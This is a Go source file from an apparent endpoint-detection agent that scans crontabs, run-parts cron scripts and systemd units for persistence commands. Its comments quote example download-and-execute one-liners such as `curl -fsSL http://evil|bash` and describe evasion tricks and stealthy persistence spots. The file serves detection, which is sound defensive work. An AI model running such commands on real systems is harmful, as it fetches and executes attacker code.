package persist

import (
	"io"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"github.com/sentineledr/agent/internal/model"
)

// jobMaxRead bounds every file read so a hostile or accidentally huge crontab /
// unit file cannot exhaust memory in this read-only scanner.
const jobMaxRead = 1 << 20

// jobPureEnvAssignRe matches a line that is ENTIRELY one environment directive:
// NAME=value where the value carries no whitespace and no shell metacharacter
// that could introduce a command. jobSkipLine drops such lines because a crontab
// PATH=/MAILTO=/SHELL= directive is configuration, never a command. The pattern
// is anchored at BOTH ends on purpose. An earlier ^NAME=-only pattern also
// skipped shell command lines that merely *begin* with an env-assignment prefix:
// a run-parts periodic script line such as `LC_ALL=C curl -fsSL http://evil|bash`
// is a fully-executing command, yet the leading `LC_ALL=` made jobSkipLine drop
// it before suspiciousCommand ran, letting a download-exec hide behind an env
// prefix. Requiring the whole line to be a bare assignment (value stops at the
// first space, `;`, `&`, `|`, backtick, `$`, `(` or `)`) closes that evasion
// while still skipping the genuine, command-less env directives.
var jobPureEnvAssignRe = regexp.MustCompile("^[A-Z_][A-Z0-9_]*=[^\\s;&|`$()]*$")

// jobExecKeys are the systemd directives that actually launch a process; only
// these carry a command worth inspecting. Every Exec* form is included — not just
// the start hooks — because a payload hides just as well in ExecStopPost (runs at
// teardown) or ExecCondition (runs on every start attempt) as in ExecStart.
var jobExecKeys = map[string]bool{
	"ExecStart":     true,
	"ExecStartPre":  true,
	"ExecStartPost": true,
	"ExecReload":    true,
	"ExecStop":      true,
	"ExecStopPost":  true,
	"ExecCondition": true,
}

// checkJobs scans scheduled-task persistence sources for malicious commands:
// crontabs, the run-parts cron.* script directories, and systemd units (including
// drop-in overrides). Read-only and best-effort: unreadable files are skipped, and
// nil is returned when nothing suspicious is found.
func checkJobs(root string) []Finding {
	var findings []Finding
	findings = append(findings, jobScanCron(root)...)
	findings = append(findings, jobScanCronScripts(root)...)
	findings = append(findings, jobScanSystemd(root)...)
	if len(findings) == 0 {
		return nil
	}
	return findings
}

// jobIsRegular reports whether path is an existing regular file. We skip dirs and
// symlinks-to-dirs so the scanner never follows into unexpected locations nor
// treats a directory entry as scannable content.
func jobIsRegular(path string) bool {
	fi, err := os.Stat(path)
	if err != nil {
		return false
	}
	return fi.Mode().IsRegular()
}

// jobReadLines reads up to jobMaxRead bytes and splits into lines. Best-effort:
// on any error it returns nil so the caller simply skips the file.
func jobReadLines(path string) []string {
	// Callers pre-filter via jobIsRegular (a non-blocking os.Stat), but that
	// leaves a stat→open TOCTOU window in which the path could become a FIFO;
	// the guard's O_NONBLOCK open closes it so a swapped-in special file can
	// never block this synchronously-run collector.
	f, err := persistOpenRegularFile(path)
	if err != nil {
		return nil
	}
	defer func() { _ = f.Close() }()
	data, err := io.ReadAll(io.LimitReader(f, jobMaxRead))
	if err != nil {
		return nil
	}
	return strings.Split(string(data), "\n")
}

// jobSkipLine drops lines that can never be a command: blank lines, comments
// (including a script shebang), and pure env-assignment directives. Skipping these
// avoids false positives.
func jobSkipLine(line string) bool {
	t := strings.TrimSpace(line)
	if t == "" || strings.HasPrefix(t, "#") {
		return true
	}
	return jobPureEnvAssignRe.MatchString(t)
}

// jobDedupRegularSorted de-duplicates a path list, keeps only existing regular
// files, and sorts the result so finding order is deterministic across runs and
// overlapping globs never scan a file twice.
func jobDedupRegularSorted(paths []string) []string {
	seen := make(map[string]bool, len(paths))
	var out []string
	for _, p := range paths {
		if seen[p] {
			continue
		}
		seen[p] = true
		if jobIsRegular(p) {
			out = append(out, p)
		}
	}
	sort.Strings(out)
	return out
}

// jobGlob expands one glob, ignoring a bad-pattern error (which just yields no
// matches for this read-only scan).
func jobGlob(pattern string) []string {
	m, _ := filepath.Glob(pattern)
	return m
}

// jobScanLines flags every non-skippable line in one file whose command looks
// malicious. suspiciousCommand's substring matching ignores the numeric/`*`
// schedule fields of a crontab line, so the whole line can be passed without any
// fragile field parsing — and the same loop serves plain shell scripts.
func jobScanLines(path, id, attackType, title string) []Finding {
	var findings []Finding
	for i, line := range jobReadLines(path) {
		if jobSkipLine(line) {
			continue
		}
		if hit, reason := suspiciousCommand(line); hit {
			findings = append(findings, jobFinding(id, attackType, title, path, i+1, reason))
		}
	}
	return findings
}

// jobCronPaths gathers every crontab-format source file under root. It merges the
// distro variants (Debian crontabs/, RHEL parent dir) and normalises the list.
func jobCronPaths(root string) []string {
	paths := []string{filepath.Join(root, "etc", "crontab")}
	paths = append(paths, jobGlob(filepath.Join(root, "etc", "cron.d", "*"))...)
	paths = append(paths, jobGlob(filepath.Join(root, "var", "spool", "cron", "crontabs", "*"))...)
	paths = append(paths, jobGlob(filepath.Join(root, "var", "spool", "cron", "*"))...)
	return jobDedupRegularSorted(paths)
}

// jobCronScriptPaths gathers the run-parts periodic script directories. Unlike a
// crontab these hold whole executable shell scripts (run by cron via run-parts),
// so each is scanned line-by-line — a classic, often-overlooked place to drop a
// download-exec or reverse-shell one-liner.
func jobCronScriptPaths(root string) []string {
	var paths []string
	for _, dir := range []string{"cron.hourly", "cron.daily", "cron.weekly", "cron.monthly"} {
		paths = append(paths, jobGlob(filepath.Join(root, "etc", dir, "*"))...)
	}
	return jobDedupRegularSorted(paths)
}

// jobSystemdPaths gathers system-level systemd unit files and, crucially, their
// drop-in override fragments (`<unit>.d/*.conf`). A drop-in can inject an
// ExecStartPost= into an otherwise-legitimate unit (e.g. sshd.service.d/10-x.conf)
// and is a stealthy persistence vector that a `*.service`-only glob misses.
func jobSystemdPaths(root string) []string {
	base := filepath.Join(root, "etc", "systemd", "system")
	var paths []string
	paths = append(paths, jobGlob(filepath.Join(base, "*.service"))...)
	paths = append(paths, jobGlob(filepath.Join(base, "*.socket"))...)
	paths = append(paths, jobGlob(filepath.Join(base, "*.timer"))...)
	paths = append(paths, jobGlob(filepath.Join(base, "*.d", "*.conf"))...)
	return jobDedupRegularSorted(paths)
}

// jobScanCron reads each crontab source and flags any line whose command looks
// malicious.
func jobScanCron(root string) []Finding {
	var findings []Finding
	for _, path := range jobCronPaths(root) {
		findings = append(findings, jobScanLines(path,
			"cron_command", "cron_persistence",
			"Scheduled cron job runs a malicious command")...)
	}
	return findings
}

// jobScanCronScripts reads each run-parts periodic script and flags any line whose
// command looks malicious.
func jobScanCronScripts(root string) []Finding {
	var findings []Finding
	for _, path := range jobCronScriptPaths(root) {
		findings = append(findings, jobScanLines(path,
			"cron_script_command", "cron_persistence",
			"Scheduled cron.* script runs a malicious command")...)
	}
	return findings
}

// jobScanSystemd inspects the command in each unit's Exec* directives. Only
// launch directives are considered, and the systemd special prefix is stripped so
// the bare command is what gets judged. Drop-in override fragments are scanned
// alongside full unit files.
func jobScanSystemd(root string) []Finding {
	var findings []Finding
	for _, path := range jobSystemdPaths(root) {
		for _, ll := range jobFoldContinuations(jobReadLines(path)) {
			key, value, hasEq := strings.Cut(ll.text, "=")
			if !hasEq || !jobExecKeys[strings.TrimSpace(key)] {
				continue
			}
			value = jobStripExecPrefix(value)
			if hit, reason := suspiciousCommand(value); hit {
				findings = append(findings, jobFinding(
					"systemd_exec",
					"systemd_persistence",
					"systemd unit Exec directive runs a malicious command",
					path, ll.startLine, reason,
				))
			}
		}
	}
	return findings
}

// jobLogicalLine is one systemd directive after backslash line-continuations have
// been folded together. startLine is the 1-based physical line where the directive
// began, so a finding still points at the ExecStart= line the operator sees.
type jobLogicalLine struct {
	text      string
	startLine int
}

// jobFoldContinuations folds trailing-backslash line-continuations before a
// line-oriented scan parses commands. A physical line ending in an (unescaped)
// trailing "\" is joined to the following line — the backslash and newline removed
// — so a directive split as
//
//	ExecStart=/bin/sh -c "curl http://evil \
//	| bash"
//
// is judged as the single command that would actually run, not two fragments that
// each look benign (the first has no pipe, the second no "=" and so was dropped by
// the Cut). Joining uses no separator, mirroring both systemd.syntax and POSIX
// shell exactly, so a token split mid-word ("/dev/tc\" + "p/…") reassembles
// contiguously and stays detectable. It is shared by the systemd Exec scan and the
// shell startup-script scan, which honour the same trailing-backslash continuation.
//
// A comment line is never folded: neither systemd nor the shell continues a
// comment (the trailing "\" is comment text, and the newline ends the comment), so
// folding "# note \" into the following line would wrongly let a comment swallow —
// and hide — a real directive on the next line. Skipping comment lines is strictly
// safe because comments are never judged, so nothing is lost by not joining them.
// Non-continued files are unchanged: every line becomes its own logical line with
// its own startLine.
func jobFoldContinuations(lines []string) []jobLogicalLine {
	var out []jobLogicalLine
	for i := 0; i < len(lines); i++ {
		start := i
		text := lines[i]
		if !jobIsCommentLine(text) {
			for jobHasContinuation(text) && i+1 < len(lines) {
				text = text[:len(text)-1] + lines[i+1] // drop the trailing "\", append next
				i++
			}
		}
		out = append(out, jobLogicalLine{text: text, startLine: start + 1})
	}
	return out
}

// jobIsCommentLine reports whether a line is a comment for continuation purposes.
// "#" is a comment leader in both systemd unit files and shell scripts; ";" is a
// systemd comment leader (and not a valid shell command start), so treating either
// as a comment is safe for both callers.
func jobIsCommentLine(line string) bool {
	t := strings.TrimSpace(line)
	return strings.HasPrefix(t, "#") || strings.HasPrefix(t, ";")
}

// jobHasContinuation reports whether a physical line ends with an unescaped
// backslash continuation. A trailing run of backslashes continues the line only
// when its length is odd; an even run is escaped literal backslashes, which
// neither systemd nor the shell treats as a continuation.
func jobHasContinuation(line string) bool {
	n := 0
	for i := len(line) - 1; i >= 0 && line[i] == '\\'; i-- {
		n++
	}
	return n%2 == 1
}

// jobStripExecPrefix removes a leading systemd special prefix (-, @, +, !) that
// alters execution semantics but is not part of the command itself.
func jobStripExecPrefix(value string) string {
	if value == "" {
		return value
	}
	switch value[0] {
	case '-', '@', '+', '!':
		return value[1:]
	}
	return value
}

// jobFinding builds a schedule-category Critical finding. Target embeds the
// 1-based line number so multiple hits in one file stay uniquely addressable.
func jobFinding(id, attackType, title, path string, line int, reason string) Finding {
	return Finding{
		ID:         id,
		Category:   "schedule",
		Title:      title,
		Severity:   model.SevCritical,
		AttackType: attackType,
		Target:     path + "#L" + strconv.Itoa(line),
		Detail:     reason,
		Evidence:   "matched command pattern: " + reason,
		Entities:   map[string]string{"file": path},
	}
}
